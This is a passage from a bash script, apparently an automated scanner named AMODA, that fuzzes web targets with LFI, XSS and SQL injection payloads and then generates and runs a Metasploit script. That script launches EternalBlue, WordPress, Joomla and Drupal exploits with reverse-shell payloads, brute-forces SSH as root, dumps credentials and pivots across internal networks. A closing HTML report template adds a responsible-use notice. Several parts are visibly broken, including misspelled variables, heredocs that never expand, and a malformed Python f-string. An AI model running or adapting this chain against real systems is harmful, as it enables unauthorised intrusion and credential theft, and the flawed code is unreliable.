            echo -e "\n=== Nuclei Scan: $url ===" >> "$nuclei_output"
            nuclei -u "$url" -t "$NUCLEI_TEMPLATES/vulnerabilities/" -severity medium,high,critical -silent -j -o "$scan_dir/nuclei_$(echo $url | md5sum | cut -d' ' -f1).json" >> "$nuclei_output" 2>&1
        done
    
    # 12. Advanced Fuzzing with ffuf and wfuzz
    echo -e "\n${BLUE}[*]${NC} Starting advanced fuzzing with ffuf and wfuzz..."
    local fuzzing_dir="$scan_dir/advanced_fuzzing"
    mkdir -p "$fuzzing_dir"
    
    # Get all unique base URLs
    grep -r -o 'http[s]\?://[^/]\+' "$SCAN_DIR" --include="*.txt" --include="*.json" | \
        sort -u | while read -r base_url; do
            
        echo -e "\n${YELLOW}[*]${NC} Fuzzing: $base_url"
        
        # Directory/Path Fuzzing
        echo -e "\n${CYAN}[*] Directory Fuzzing${NC}" | tee -a "$fuzzing_dir/directory_fuzzing.txt"
        ffuf -u "$base_url/FUZZ" -w "$WORDLISTS/dirb/common.txt" -t 50 -o "$fuzzing_dir/ffuf_dir_$(echo $base_url | md5sum | cut -d' ' -f1).json" -of json -v 2>&1 | \
            tee -a "$fuzzing_dir/directory_fuzzing.txt"
        
        # Parameter Fuzzing
        echo -e "\n${CYAN}[*] Parameter Fuzzing${NC}" | tee -a "$fuzzing_dir/parameter_fuzzing.txt"
        ffuf -u "$base_url/index.php?FUZZ=test" -w "$WORDLISTS/parameters.txt" -t 50 -o "$fuzzing_dir/ffuf_param_$(echo $base_url | md5sum | cut -d' ' -f1).json" -of json -v 2>&1 | \
            tee -a "$fuzming_dir/parameter_fuzzing.txt"
        
        # File Extension Fuzzing
        echo -e "\n${CYAN}[*] Extension Fuzzing${NC}" | tee -a "$fuzzing_dir/extension_fuzzing.txt"
        for ext in php bak old tmp txt; do
            wfuzz -c -z file,"$WORDLISTS/common.txt" --hc 404 "$base_url/FUZZ.$ext" 2>&1 | \
                tee -a "$fuzzing_dir/extension_fuzzing.txt"
        done
        
        # HTTP Method Fuzzing
        echo -e "\n${CYAN}[*] HTTP Method Fuzzing${NC}" | tee -a "$fuzzing_dir/method_fuzzing.txt"
        for method in GET POST PUT DELETE PATCH OPTIONS HEAD; do
            echo -e "\n=== $method ===" | tee -a "$fuzzing_dir/method_fuzzing.txt"
            curl -X $method -s -k -I "$base_url" -H "User-Agent: AMODAFTW" | \
                tee -a "$fuzzing_dir/method_fuzzing.txt"
        done
        
        # Header Fuzzing
        echo -e "\n${CYAN}[*] Header Fuzzing${NC}" | tee -a "$fuzzing_dir/header_fuzzing.txt"
        while read -r header; do
            echo -e "\n=== $header ===" | tee -a "$fuzzing_dir/header_fuzzing.txt"
            curl -s -k -I -H "$header: test" "$base_url" | \
                tee -a "$fuzzing_dir/header_fuzzing.txt"
        done < "$WORDLISTS/headers.txt"
        
        # API Fuzzing
        echo -e "\n${CYAN}[*] API Fuzzing${NC}" | tee -a "$fuzzing_dir/api_fuzzing.txt"
        for endpoint in api v1 rest graphql; do
            ffuf -u "$base_url/$endpoint/FUZZ" -w "$WORDLISTS/api/endpoints.txt" -t 50 -o "$fuzzing_dir/ffuf_api_${endpoint}_$(echo $base_url | md5sum | cut -d' ' -f1).json" -of json -v 2>&1 | \
                tee -a "$fuzzing_dir/api_fuzzing.txt"
        done
        
        # LFI Fuzzing
        echo -e "\n${CYAN}[*] LFI Fuzzing${NC}" | tee -a "$fuzzing_dir/lfi_fuzzing.txt"
        while read -r lfi_payload; do
            echo -e "\n=== $lfi_payload ===" | tee -a "$fuzzing_dir/lfi_fuzzing.txt"
            curl -s -k "$base_url$lfi_payload" -H "User-Agent: AMODAFTW" | head -c 500 | \
                tee -a "$fuzzing_dir/lfi_fuzzing.txt"
        done < "$WORDLISTS/lfi.txt"
        
        # XSS Fuzzing
        echo -e "\n${CYAN}[*] XSS Fuzzing${NC}" | tee -a "$fuzzing_dir/xss_fuzzing.txt"
        while read -r xss_payload; do
            echo -e "\n=== $xss_payload ===" | tee -a "$fuzzing_dir/xss_fuzzing.txt"
            curl -s -k -G --data-urlencode "q=$xss_payload" "$base_url/search" | \
                tee -a "$fuzzing_dir/xss_fuzzing.txt"
        done < "$WORDLISTS/xss.txt"
        
        # SQLi Fuzzing
        echo -e "\n${CYAN}[*] SQL Injection Fuzzing${NC}" | tee -a "$fuzming_dir/sqli_fuzzing.txt"
        while read -r sqli_payload; do
            echo -e "\n=== $sqli_payload ===" | tee -a "$fuzzing_dir/sqli_fuzzing.txt"
            curl -s -k -G --data-urlencode "id=$sqli_payload" "$base_url/view.php" | \
                tee -a "$fuzzing_dir/sqli_fuzzing.txt"
        done < "$WORDLISTS/sqli.txt"
        
        # Backup File Discovery
        echo -e "\n${CYAN}[*] Backup File Discovery${NC}" | tee -a "$fuzzing_dir/backup_discovery.txt"
        for ext in bak old tmp swp save; do
            ffuf -u "$base_url/FUZZ.$ext" -w "$WORDLISTS/common.txt" -t 50 -o "$fuzzing_dir/ffuf_backup_${ext}_$(echo $base_url | md5sum | cut -d' ' -f1).json" -of json -v 2>&1 | \
                tee -a "$fuzzing_dir/backup_discovery.txt"
        done
        
        # Hidden Parameter Discovery
        echo -e "\n${CYAN}[*] Hidden Parameter Discovery${NC}" | tee -a "$fuzzing_dir/hidden_params.txt"
        ffuf -u "$base_url/index.php?FUZZ=test" -w "$WORDLISTS/parameters.txt" -t 50 -o "$fuzzing_dir/ffuf_params_$(echo $base_url | md5sum | cut -d' ' -f1).json" -of json -v 2>&1 | \
            tee -a "$fuzzing_dir/hidden_params.txt"
        
        # Technology-Specific Fuzzing
        echo -e "\n${CYAN}[*] Technology-Specific Fuzzing${NC}" | tee -a "$fuzzing_dir/tech_specific.txt"
        
        # WordPress specific
        if echo "$base_url" | grep -qi "wordpress\|wp-"; then
            echo -e "\n=== WordPress Specific ===" | tee -a "$fuzzing_dir/tech_specific.txt"
            ffuf -u "$base_url/wp-content/plugins/FUZZ/readme.txt" -w "$WORDLISTS/wordlists/wordpress/plugins.txt" -t 50 | \
                tee -a "$fuzzing_dir/tech_specific.txt"
        fi
        
        # Joomla specific
        if echo "$base_url" | grep -qi "joomla"; then
            echo -e "\n=== Joomla Specific ===" | tee -a "$fuzzing_dir/tech_specific.txt"
            ffuf -u "$base_url/components/com_FUZZ/" -w "$WORDLISTS/wordlists/joomla/components.txt" -t 50 | \
                tee -a "$fuzzing_dir/tech_specific.txt"
        fi
        
    done
    
    echo -e "\n${GREEN}[+]${NC} Advanced fuzzing completed!"
    echo -e "Fuzzing results saved to: $fuzzing_dir"
    
    echo -e "\n${GREEN}[+]${NC} Enhanced vulnerability analysis and exploitation completed!"
    echo -e "Results saved to: $scan_dir"
}

# Run Metasploit exploits based on scan findings
run_metasploit_exploits() {
    echo -e "\n${BLUE}[*]${NC} Starting automated exploitation with Metasploit..."
    
    # Create Metasploit resource script
    local msf_script="$SCAN_DIR/exploits/msf_autopwn.rc"
    
    # Initialize the resource script
    cat > "$msf_script" << EOF
# Metasploit Auto-Exploitation Script
# Generated by AMODA Scanner
# Target: $TARGET
# Date: $(date)

# Set global options
setg TIMEOUT 30
setg VERBOSE true
setg ExitOnSession false

# Import scan results
EOF

    # Process Nmap results for exploitation
    if [ -f "$SCAN_DIR/nmap/scan.xml" ]; then
        echo -e "${BLUE}[*]${NC} Processing Nmap results for exploitation..."
        
        # Convert Nmap XML to Metasploit database
        msfdb start
        msfconsole -q -x "db_import $SCAN_DIR/nmap/scan.xml; exit"
        
        # Add services to resource script
        echo -e "${BLUE}[*]${NC} Generating Metasploit modules based on services..."
        
        # Check for common vulnerable services
        if grep -q "open.*http" "$SCAN_DIR/nmap/scan.nmap"; then
            echo -e "${BLUE}[*]${NC} Web server detected, adding web modules..."
            cat >> "$msf_script" << 'EOWEB'
# Web Server Modules
use auxiliary/scanner/http/dir_scanner
set THREADS 10
set VERBOSE false
services -p 80,443,8080,8443 -R
run

# Check for common web vulnerabilities
use auxiliary/scanner/http/wordpress_scanner
services -p 80,443,8080,8443 -R
run

use auxiliary/scanner/http/joomla_plugins
services -p 80,443,8080,8443 -R
run

use auxiliary/scanner/http/ssl_version
services -p 443,8443 -R
run
EOWEB
        fi
        
        # Add SMB modules if SMB is detected
        if grep -q "open.*smb" "$SCAN_DIR/nmap/scan.nmap"; then
            echo -e "${BLUE}[*]${NC} SMB service detected, adding SMB modules..."
            cat >> "$msf_script" << 'EOSMB'
# SMB Modules
use auxiliary/scanner/smb/smb_version
services -p 139,445 -R
run

use auxiliary/scanner/smb/smb_enumshares
services -p 139,445 -R
run

use auxiliary/scanner/smb/smb_ms17_010
services -p 139,445 -R
run

use exploit/windows/smb/ms17_010_eternalblue
services -p 445 -R
set PAYLOAD windows/x64/meterpreter/reverse_tcp
set LHOST $(hostname -I | awk '{print $1}')
set LPORT 4444
set ExitOnSession false
run -j
EOSMB
        fi
        
        # Add SSH modules if SSH is detected
        if grep -q "open.*ssh" "$SCAN_DIR/nmap/scan.nmap"; then
            echo -e "${BLUE}[*]${NC} SSH service detected, adding SSH modules..."
            cat >> "$msf_script" << 'EOSSH'
# SSH Modules
use auxiliary/scanner/ssh/ssh_version
services -p 22 -R
run

use auxiliary/scanner/ssh/ssh_enumusers
services -p 22 -R
set USER_FILE /usr/share/wordlists/metasploit/unix_users.txt
run

use auxiliary/scanner/ssh/ssh_login
services -p 22 -R
set USERNAME root
set PASS_FILE /usr/share/wordlists/rockyou.txt
set STOP_ON_SUCCESS true
run
EOSSH
        fi
    fi
    
    # Process web vulnerabilities for exploitation
    if [ -f "$SCAN_DIR/vulnerabilities/combined_nuclei.json" ]; then
        echo -e "${BLUE}[*]${NC} Processing web vulnerabilities for exploitation..."
        
        # Extract high confidence vulnerabilities
        jq -r '.[] | select(.severity == "high" or .severity == "critical") | .template' "$SCAN_DIR/vulnerabilities/combined_nuclei.json" | sort -u > "$SCAN_DIR/exploits/high_risk_vulns.txt"
        
        # Add web exploit modules based on findings
        while read -r vuln; do
            case $vuln in
                *"wordpress"*)
                    echo -e "${YELLOW}[!]${NC} Adding WordPress exploit modules..."
                    cat >> "$msf_script" << 'EOWP'
# WordPress Exploits
use exploit/unix/webapp/wp_admin_shell_upload
set TARGETURI /
set RHOSTS file:$SCAN_DIR/subdomains/all_subs.txt
set LHOST $(hostname -I | awk '{print $1}')
set LPORT 4444
set TARGET 0
set PAYLOAD php/meterpreter/reverse_tcp
set ExitOnSession false
run -j
EOWP
                    ;;
                *"joomla"*)
                    echo -e "${YELLOW}[!]${NC} Adding Joomla exploit modules..."
                    cat >> "$msf_script" << 'EOJOOMLA'
# Joomla Exploits
use exploit/multi/http/joomla_http_header_rce
set TARGETURI /
set RHOSTS file:$SCAN_DIR/subdomains/all_subs.txt
set LHOST $(hostname -I | awk '{print $1}')
set LPORT 4444
set PAYLOAD php/meterpreter/reverse_tcp
set ExitOnSession false
run -j
EOJOOMLA
                    ;;
                *"drupal"*)
                    echo -e "${YELLOW}[!]${NC} Adding Drupal exploit modules..."
                    cat >> "$msf_script" << 'EODRUPAL'
# Drupal Exploits
use exploit/unix/webapp/drupal_drupalgeddon2
set TARGETURI /
set RHOSTS file:$SCAN_DIR/subdomains/all_subs.txt
set LHOST $(hostname -I | awk '{print $1}')
set LPORT 4444
set PAYLOAD php/meterpreter/reverse_tcp
set ExitOnSession false
run -j
EODRUPAL
                    ;;
            esac
        done < "$SCAN_DIR/exploits/high_risk_vulns.txt"
    fi
    
    # Add post-exploitation modules
    cat >> "$msf_script" << 'EOPOST'

# Post-Exploitation
sessions -l -v
sessions -i -1
run post/multi/manage/shell_to_meterpreter
background

# Dump credentials
sessions -i -1
run post/windows/gather/credentials/credential_collector
run post/linux/gather/hashdump
background

# Network reconnaissance
sessions -i -1
run post/multi/gather/arp_scanner RHOSTS 192.168.1.0/24
run post/multi/gather/ping_sweep RHOSTS 192.168.1.0/24
background

# Privilege escalation
sessions -i -1
run post/multi/recon/local_exploit_suggester
background

# Lateral movement
sessions -i -1
run post/windows/gather/enum_shares
run post/multi/manage/autoroute
run post/multi/manage/portscan
background
EOPOST

    # Execute the Metasploit resource script
    echo -e "${BLUE}[*]${NC} Starting Metasploit with generated resource script..."
    msfconsole -q -r "$msf_script" -o "$SCAN_DIR/exploits/msf_console_output.txt"
    
    # Process any captured sessions
    if [ -f "$HOME/.msf4/loot/*" ]; then
        mkdir -p "$SCAN_DIR/loot/msf_loot"
        cp -r "$HOME/.msf4/loot/"* "$SCAN_DIR/loot/msf_loot/"
    fi
    
    echo -e "${GREEN}[+]${NC} Metasploit exploitation completed!"
}

# Generate final report
generate_final_report() {
    echo -e "\n${BLUE}[*]${NC} Generating final report..."
    
    # Create HTML report
    local report_file="$SCAN_DIR/reports/final_report_$(date +%Y%m%d_%H%M%S).html"
    
    # Generate report using Python
    python3 -c "
import os
import json
from datetime import datetime

def get_vuln_stats():
    stats = {'critical': 0, 'high': 0, 'medium': 0, 'low': 0, 'info': 0}
    if os.path.exists('$SCAN_DIR/vulnerabilities/combined_nuclei.json'):
        with open('$SCAN_DIR/vulnerabilities/combined_nuclei.json') as f:
            vulns = json.load(f)
            for vuln in vulns:
                sev = vuln.get('severity', 'info').lower()
                if sev in stats:
                    stats[sev] += 1
    return stats

def generate_html():
    vuln_stats = get_vuln_stats()
    total_vulns = sum(vuln_stats.values())
    
    html = f'''<html>
<!-- report_template.html - Jinja2-compatible template for AMODA Scanner final report -->
<!doctype html>
<html lang="en">
<head>
  <meta charset="utf-8" />
  <meta name="viewport" content="width=device-width,initial-scale=1" />
  <title>AMODA Scanner — Final Report</title>

  <!-- Lightweight, modern styles + print-friendly -->
  <style>
    :root{
      --bg:#f7f9fb;
      --card:#ffffff;
      --muted:#6b7280;
      --accent:#0ea5a4;
      --critical:#ef4444;
      --high:#f59e0b;
      --medium:#f97316;
      --low:#3b82f6;
      --info:#9ca3af;
      --radius:10px;
      --max-width:1100px;
      --mono: ui-monospace, SFMono-Regular, Menlo, Monaco, "Roboto Mono", "Courier New", monospace;
      --sans: Inter, system-ui, -apple-system, "Segoe UI", Roboto, "Helvetica Neue", Arial;
    }
    html,body{height:100%;}
    body{
      margin:0;
      font-family:var(--sans);
      background:linear-gradient(180deg,#f2f6fa,white);
      color:#0f172a;
      -webkit-font-smoothing:antialiased;
      line-height:1.45;
      padding:24px;
      display:flex;
      justify-content:center;
      box-sizing:border-box;
    }
    .wrap{
      width:100%;
      max-width:var(--max-width);
      background:transparent;
    }

    header.report-header{
      background:var(--card);
      border-radius:var(--radius);
      padding:20px 24px;
      box-shadow:0 6px 18px rgba(15,23,42,0.06);
      display:flex;
      gap:16px;
      align-items:center;
      margin-bottom:18px;
    }
    header .title{
      flex:1;
    }
    header h1{
      margin:0;
      font-size:1.25rem;
      letter-spacing:-0.01em;
    }
    header p{ margin:4px 0 0; color:var(--muted); font-size:0.95rem }

    .meta-grid{
      display:grid;
      grid-template-columns:repeat(auto-fit,minmax(180px,1fr));
      gap:10px;
      margin-top:12px;
    }
    .meta{
      background:linear-gradient(180deg,#fcffff, #f8fafb);
      padding:10px 12px;
      border-radius:8px;
      border:1px solid #eef2f7;
      font-size:0.92rem;
      color:var(--muted);
    }
    .summary{
      display:flex;
      gap:12px;
      margin:18px 0;
      align-items:stretch;
      flex-wrap:wrap;
    }

    .score-card{
      background:var(--card);
      padding:16px;
      border-radius:10px;
      box-shadow:0 4px 14px rgba(2,6,23,0.04);
      flex:1 1 240px;
    }
    .score-card h2{ margin:0 0 6px 0; font-size:1rem }
    .score-total{
      font-family:var(--mono);
      font-size:1.5rem;
      font-weight:700;
      margin-top:6px;
      color:#111827;
    }

    .badges{
      display:flex;
      gap:8px;
      margin-top:12px;
      flex-wrap:wrap;
    }
    .badge{
      padding:8px 12px;
      border-radius:999px;
      color:white;
      font-weight:600;
      font-size:0.9rem;
      display:inline-flex;
      align-items:center;
      gap:8px;
      box-shadow:0 2px 6px rgba(2,6,23,0.06);
    }
    .badge .dot{ width:10px;height:10px;border-radius:50%;display:inline-block }
    .critical{ background:var(--critical) }
    .high{ background:var(--high) }
    .medium{ background:var(--medium) }
    .low{ background:var(--low) }
    .info{ background:var(--info); color:white }

    /* Findings list */
    section.findings{
      margin-top:18px;
      display:grid;
      gap:12px;
    }
    .finding-row{
      background:var(--card);
      border-radius:10px;
      padding:12px 14px;
      border-left:6px solid transparent;
      display:grid;
      grid-template-columns: 1fr auto;
      gap:12px;
      align-items:start;
    }
    .finding-row h3{ margin:0; font-size:1rem }
    .finding-meta{ color:var(--muted); font-size:0.88rem; margin-top:6px }
    .finding-desc{ margin-top:10px; color:#111827; font-size:0.95rem }
    .sev-critical{ border-left-color:var(--critical); background:linear-gradient(180deg,#fff5f5,#fff) }
    .sev-high{ border-left-color:var(--high); background:linear-gradient(180deg,#fffaf1,#fff) }
    .sev-medium{ border-left-color:var(--medium); background:linear-gradient(180deg,#fffbf0,#fff) }
    .sev-low{ border-left-color:var(--low); background:linear-gradient(180deg,#f5faff,#fff) }
    .sev-info{ border-left-color:var(--info); background:linear-gradient(180deg,#fafafa,#fff) }

    .details{
      font-size:0.9rem;
      color:var(--muted);
      margin-top:8px;
    }

    /* Table for full findings */
    .table{
      width:100%;
      border-collapse:collapse;
      margin-top:8px;
      background:var(--card);
      border-radius:10px;
      overflow:hidden;
      box-shadow:0 6px 18px rgba(2,6,23,0.04);
    }
    .table thead th{
      text-align:left;
      padding:12px 14px;
      font-size:0.85rem;
      color:var(--muted);
      border-bottom:1px solid #eef2f7;
    }
    .table tbody td{
      padding:12px 14px;
      font-size:0.95rem;
      border-bottom:1px solid #fbfdfe;
    }

    /* small utilities */
    .muted{ color:var(--muted) }
    .right{ text-align:right }
    .monos{ font-family:var(--mono); font-size:0.95rem; color:#0f172a }
    footer{ margin-top:20px; color:var(--muted); font-size:0.9rem; text-align:center }

    /* responsive */
    @media (max-width:760px){
      header.report-header{ flex-direction:column; align-items:flex-start }
      .summary{ flex-direction:column }
    }

    /* print */
    @media print{
      body{ padding:0; background:white }
      .wrap{ box-shadow:none; }
      header.report-header, .score-card, .table{ box-shadow:none }
    }
  </style>
</head>
<body>
  <div class="wrap" role="main" aria-labelledby="report-title">
    <header class="report-header">
      <div class="title">
        <h1 id="report-title">AMODA Scanner — Final Report</h1>
        <p class="muted">Target: <strong>{{ target|e }}</strong> • Scan date: <strong>{{ scan_date }}</strong></p>
        <div class="meta-grid" aria-hidden="false">
          <div class="meta">Scan mode: <strong>{{ scan_mode }}</strong></div>
          <div class="meta">Duration: <strong>{{ scan_duration }}</strong></div>
          <div class="meta">Total requests: <strong>{{ total_requests }}</strong></div>
          <div class="meta">Raw output: <a href="{{ raw_archive_path }}" class="muted" target="_blank" rel="noopener noreferrer">{{ raw_archive_name }}</a></div>
        </div>
      </div>

      <div style="min-width:220px;">
        <div class="score-card" aria-label="Scan summary">
          <h2>Vulnerability Summary</h2>
          <div class="score-total">{{ total_vulns }}</div>
          <div class="badges" aria-hidden="true">
            <div class="badge critical"><span class="dot" style="background:var(--critical)"></span> Critical: {{ vuln_stats.critical }}</div>
            <div class="badge high"><span class="dot" style="background:var(--high)"></span> High: {{ vuln_stats.high }}</div>
            <div class="badge medium"><span class="dot" style="background:var(--medium)"></span> Medium: {{ vuln_stats.medium }}</div>
            <div class="badge low"><span class="dot" style="background:var(--low)"></span> Low: {{ vuln_stats.low }}</div>
            <div class="badge info"><span class="dot" style="background:var(--info)"></span> Info: {{ vuln_stats.info }}</div>
          </div>
        </div>
      </div>
    </header>

    <!-- Top findings (first N important) -->
    <section class="findings" aria-labelledby="top-findings-title">
      <h2 id="top-findings-title">Top Findings</h2>
      {% if top_findings %}
        {% for f in top_findings %}
          {% set sev = (f.severity or 'info')|lower %}
          <article class="finding-row sev-{{ sev }}" aria-labelledby="finding-{{ loop.index }}">
            <div>
              <h3 id="finding-{{ loop.index }}">{{ f.name|e }} <small class="muted">({{ sev|upper }})</small></h3>
              <div class="finding-meta">Source: <span class="monos">{{ f.tool|e }}</span> • Endpoint: <span class="monos">{{ f.location|e }}</span></div>
              <div class="finding-desc">{{ f.description|default('No description provided')|e }}</div>
              <div class="details">
                Evidence: <code class="monos">{{ f.evidence|default('—')|e }}</code><br />
                Time: <span class="muted">{{ f.timestamp }}</span>
              </div>
            </div>
            <div style="text-align:right; min-width:160px;">
              <div style="font-weight:700; font-size:0.95rem">{{ f.confidence|default('medium')|capitalize }}</div>
              <div style="margin-top:10px;">
                <a href="{{ f.raw_path }}" target="_blank" rel="noopener" class="muted">Raw</a>
                &nbsp;|&nbsp;
                <a href="mailto:?subject=AMODA%20finding%20{{ f.name|urlencode }}&body={{ f.location|urlencode }}%0A%0A{{ f.description|urlencode }}" class="muted">Share</a>
              </div>
            </div>
          </article>
        {% endfor %}
      {% else %}
        <p class="muted">No top findings — everything looks clean in passive checks.</p>
      {% endif %}
    </section>

    <!-- Full findings table -->
    <section style="margin-top:22px;">
      <h2>All Findings</h2>
      <table class="table" role="table" aria-label="All findings table">
        <thead>
          <tr>
            <th>Severity</th>
            <th>Issue</th>
            <th>Target / Endpoint</th>
            <th>Source</th>
            <th class="right">Confidence</th>
          </tr>
        </thead>
        <tbody>
          {% for f in findings %}
            <tr>
              <td><strong style="color:
                {% if f.severity|lower == 'critical' %}{{ 'var(--critical)' }}
                {% elif f.severity|lower == 'high' %}{{ 'var(--high)' }}
                {% elif f.severity|lower == 'medium' %}{{ 'var(--medium)' }}
                {% elif f.severity|lower == 'low' %}{{ 'var(--low)' }}
                {% else %}{{ 'var(--info)' }}
                {% endif %};">
                {{ f.severity|upper if f.severity else 'INFO' }}</strong></td>
              <td>{{ f.name|e }}</td>
              <td class="monos">{{ f.location|e }}</td>
              <td class="muted monos">{{ f.tool|e }}</td>
              <td class="right">{{ f.confidence|default('medium')|capitalize }}</td>
            </tr>
          {% endfor %}
        </tbody>
      </table>
    </section>

    <!-- Recommendations -->
    <section style="margin-top:18px;">
      <h2>Recommendations</h2>
      <ul>
        <li><strong>Patch first:</strong> Remediate Critical and High items immediately; document fixes and retest.</li>
        <li><strong>Harden configuration:</strong> Remove unnecessary services, tighten CORS, CSP and security headers.</li>
        <li><strong>Sanitize inputs:</strong> Apply server-side validation and output encoding to mitigate injection/XSS.</li>
        <li><strong>Monitoring:</strong> Enable logging & alerting for suspicious activity and failed auth attempts.</li>
        <li><strong>Retest:</strong> Schedule periodic automated scans and manual verification for complex findings.</li>
      </ul>
    </section>

    <footer>
      <p><strong>Legal / Responsible Use:</strong> This report is intended only for systems you own or are authorized to test. Do not run scans against third-party systems without explicit permission.</p>
      <p>Generated by AMODA Scanner • {{ gen_time }}</p>
    </footer>
  </div>

  <!-- Minimal JS: small helpers (client-side filtering / toggles) -->
  <script>
    (function(){
      // Simple client-side severity filter if URL has ?min_sev=high etc.
      function severityRank(s){ s=(s||'info').toLowerCase(); return {critical:4,high:3,medium:2,low:1,info:0}[s]||0; }
      const url = new URL(location);
      const min = url.searchParams.get('min_sev');
      if(min){
        const rows = document.querySelectorAll('.table tbody tr');
        rows.forEach(r=>{
          const sev = (r.querySelector('td:first-child strong')?.textContent||'info').toLowerCase();
          if(severityRank(sev) < severityRank(min)) r.style.display='none';
        });
      }
    })();
  </script>
</body>
</html>

</html>
'''
    return html

# Generate and save the report
with open('$report_file', 'w') as f:
    f.write(generate_html())
"

    echo -e "${GREEN}[+]${NC} Final report generated: $report_file"
    
    # Generate executive summary
    echo -e "\n${GREEN}=== SCAN SUMMARY ===${NC}"
    echo -e "Target: $TARGET"
    echo -e "Scan ID: $(basename "$SCAN_DIR")"
    echo -e "Scan completed: $(date)"
    echo -e "\n${GREEN}--- Findings ---${NC}"
    
    if [ -f "$SCAN_DIR/vulnerabilities/combined_nuclei.json" ]; then
        echo "Vulnerabilities found:"
        jq -r 'group_by(.severity)[] | "\(.[0].severity | ascii_upcase): \(length)"' "$SCAN_DIR/vulnerabilities/combined_nuclei.json" | sort -r
    else
        echo "No vulnerability data found."
    fi
    
    echo -e "\n${GREEN}--- Next Steps ---${NC}"
    echo "1. Review the full report at: $report_file"
    echo "2. Address critical and high severity findings immediately"
    echo "3. Consider a penetration test for in-depth security assessment"
    echo -e "\n${GREEN}Scan completed successfully!${NC}"
}

exit 0
